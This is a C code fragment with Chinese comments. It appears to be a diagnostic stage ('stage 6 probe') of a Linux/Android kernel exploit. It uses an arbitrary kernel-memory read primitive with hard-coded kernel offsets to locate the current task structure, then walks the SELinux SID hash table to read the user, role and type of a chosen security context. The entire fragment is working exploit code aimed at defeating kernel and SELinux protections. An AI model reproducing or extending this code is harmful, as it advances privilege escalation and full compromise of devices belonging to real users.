        /* ---------- 阶段 6 探针：诊断 type 名查找失败原因 ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0;
          noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          if (taskp < 0xffffffc000000000ULL) return 21;
          uint64_t htab = 0;
          noh_kread(hfd, (uintptr_t)(g_text + 0x03105f78ULL), &htab, 8);
          uint64_t tbl_type = 0;
          noh_kread(hfd, (uintptr_t)(g_text + 0x03105d80ULL + 0x98 + 0x08), &tbl_type, 8);
          /* 找 sid=1586 的节点 */
          unsigned want = 1586;
          uint64_t node = 0;
          noh_kread(hfd, (uintptr_t)(htab + (uint64_t)(want & 0x7f) * 8), &node, 8);
          int guard = 0;
          while (node >= 0xffffffc000000000ULL && guard++ < 4000) {
            uint64_t nd[11];
            memset(nd, 0, sizeof(nd));
            if (noh_kread(hfd, (uintptr_t)node, nd, 0x58) != 0x58) { LOG("[-] node kread fail"); break; }
            unsigned sid = (unsigned)(nd[0] & 0xffffffffULL);
            if (sid == want) {
              unsigned user = (unsigned)(nd[1] & 0xffffffffULL);
              unsigned role = (unsigned)(nd[1] >> 32);
              unsigned type = (unsigned)(nd[2] & 0xffffffffULL);
              unsigned len = (unsigned)(nd[2] >> 32);
              LOG("[*] sid 1586 node=%016llx user=%u role=%u type=%u len=%u",
                  (unsigned long long)node, user, role, type, len);
              uint64_t np = 0;
              errno = 0;
              ssize_t rt = noh_kread(hfd, (uintptr_t)(tbl_type + (uint64_t)(type - 1) * 8), &np, 8);
              LOG("[*] type table lookup type=%u: ret=%zd errno=%d np=%016llx (tbl_type=%016llx)",
                  type, rt, errno, (unsigned long long)np, (unsigned long long)tbl_type);
              if (np >= 0xffffffc000000000ULL) {
                char nm[64]; memset(nm, 0, sizeof(nm));
                errno = 0;
                ssize_t rn = noh_kread(hfd, (uintptr_t)np, nm, 63);
                LOG("[*] type name kread ret=%zd errno=%d str='%s'", rn, errno, nm);
              }
              uint64_t raw[4]; memset(raw, 0, sizeof(raw));
              noh_kread(hfd, (uintptr_t)(tbl_type + (uint64_t)(type - 1) * 8), raw, 32);
              LOG("[*] raw tbl around: %016llx %016llx %016llx %016llx",
                  (unsigned long long)raw[0], (unsigned long long)raw[1],
                  (unsigned long long)raw[2], (unsigned long long)raw[3]);
              break;
            }
            node = nd[10];
          }
          return 250;
        }
